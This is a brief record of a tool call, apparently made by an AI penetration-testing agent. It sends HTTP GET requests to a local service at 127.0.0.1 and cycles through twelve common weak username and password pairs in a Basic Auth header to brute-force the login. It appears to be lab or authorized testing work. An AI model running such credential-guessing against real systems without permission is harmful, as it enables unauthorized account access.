# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 Basic Auth 尝试常见弱口令组合","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":6,"exclude-size":"400-600","fuzztag":true,"headers":{"Authorization":"Basic {{base64({{params(cred)}})}}"},"max-body-size":400,"max-requests":12,"method":"GET","timeout":10,"url":"http://127.0.0.1:32963/","variables":{"cred":["admin:admin","admin:password","admin:admin123","admin:123456","root:root","root:toor","user:user","test:test","guest:guest","admin:admin888","admin:P@ssw0rd","administrator:administrator"]}},"identifier":"basic_auth_bruteforce"}
```

